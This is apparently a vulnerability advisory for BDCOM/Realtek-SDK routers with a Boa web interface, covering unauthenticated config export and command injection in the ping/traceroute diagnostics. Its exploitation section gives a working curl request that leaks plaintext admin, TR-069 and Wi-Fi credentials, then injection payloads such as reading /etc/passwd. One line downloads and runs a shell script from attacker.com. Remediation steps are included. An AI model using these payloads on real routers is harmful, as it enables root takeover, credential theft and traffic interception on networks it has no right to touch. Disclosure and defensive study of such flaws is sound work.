# BDCOM Router Critical Vulnerabilities

Security research revealing critical vulnerabilities in BDCOM routers with Boa web interface.

## Summary

| CVE ID | Vulnerability | CVSS | Severity |
|--------|---------------|------|----------|
| CVE-2026-105102 | Unauthenticated Config Disclosure | 8.8 | HIGH |
| CVE-2026-105108 | OS Command Injection (Ping6/Tracert) | 7.2 | HIGH |
| **Chained** | Unauthenticated RCE | 9.8 | CRITICAL |

## Affected Devices

- Vendor: BDCOM (Shanghai Baud Data Communication Co., Ltd.)
- Interface: Boa HTTP Server
- Also affects: Realtek SDK based routers (ZTE, Netis, Totolink, Tenda, GPON/ADSL routers)

## Vulnerability Details

### CVE-2026-105102: Unauthenticated Configuration Disclosure

The `/boaform/admin/formSaveConfig` endpoint fails to validate user authentication. An unauthenticated attacker can download the complete XML configuration containing plaintext credentials.

**Exposed Credentials:**
- `SUSER_NAME` / `SUSER_PASSWORD` - Superadmin credentials
- `CWMP_ACS_USERNAME` / `CWMP_ACS_PASSWORD` - TR-069 credentials
- WiFi passphrases
- PPPoE credentials

**CWE:** CWE-306 (Missing Authentication), CWE-312 (Cleartext Storage)

**CVSS:** 8.8 (AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)

### CVE-2026-105108: OS Command Injection

The diagnostic utilities (Ping6, Tracert, Ping, Tracert6) pass user input directly to system shell without sanitization.

**Affected Endpoints:**
- Diagnostics -> Ping6
- Diagnostics -> Tracert
- Diagnostics -> Ping
- Diagnostics -> Tracert6

**CWE:** CWE-78 (OS Command Injection)

**CVSS:** 7.2 (AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H)

## Exploitation

### Step 1: Extract Configuration (No Auth Required)

```bash
curl -X POST "http://192.168.123.1/boaform/admin/formSaveConfig" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "save_cs=Backup...&postSecurityFlag=52232"
```

Response contains plaintext credentials:

```xml
<Value Name="SUSER_PASSWORD" Value="[REDACTED]"/>
<Value Name="SUSER_NAME" Value="admin"/>
<Value Name="CWMP_ACS_PASSWORD" Value="[REDACTED]"/>
```

### Step 2: Login with Extracted Credentials

Use the extracted `SUSER_NAME` and `SUSER_PASSWORD` to authenticate to the web interface.

### Step 3: Execute Commands via Ping6

Navigate to Diagnostics -> Ping6 and enter:

```
127.0.0.1;id
```

Result shows command output:

```
uid=0(root) gid=0(root)
```

### Step 4: Full RCE

Execute any command:

```
127.0.0.1;cat /etc/passwd
127.0.0.1;ls -la /
127.0.0.1;wget http://attacker.com/shell.sh -O /tmp/s && chmod +x /tmp/s && /tmp/s
```

## Impact

When chained together (Vuln #1 + Vuln #2):

- Unauthenticated Remote Code Execution as root
- Complete device takeover
- DNS hijacking
- Traffic interception (MitM)
- Lateral movement to internal network
- Modify TR-069/CWMP settings
- Persistent backdoor installation

## Remediation

1. Enforce authentication on `/boaform/admin/formSaveConfig`
2. Encrypt or redact sensitive fields in configuration exports
3. Validate Host Address input against IPv4/IPv6/FQDN regex
4. Use parameterized execution (execve) instead of system()

## Timeline

| Date | Event |
|------|-------|
| 2026-12-04 | Vulnerabilities discovered |
| 2026-12-04 | CVE-2026-105102 published |
| 2026-12-04 | CVE-2026-105108 published |

## References

- [CVE-2026-105102](https://www.cve.org/CVERecord?id=CVE-2026-105102)
- [CVE-2026-105108](https://www.cve.org/CVERecord?id=CVE-2026-105108)

## Credits

- TuranSec Research Team

---

For authorized security testing and educational purposes only.

Video PoC : https://t.me/sploitus_agency/1449
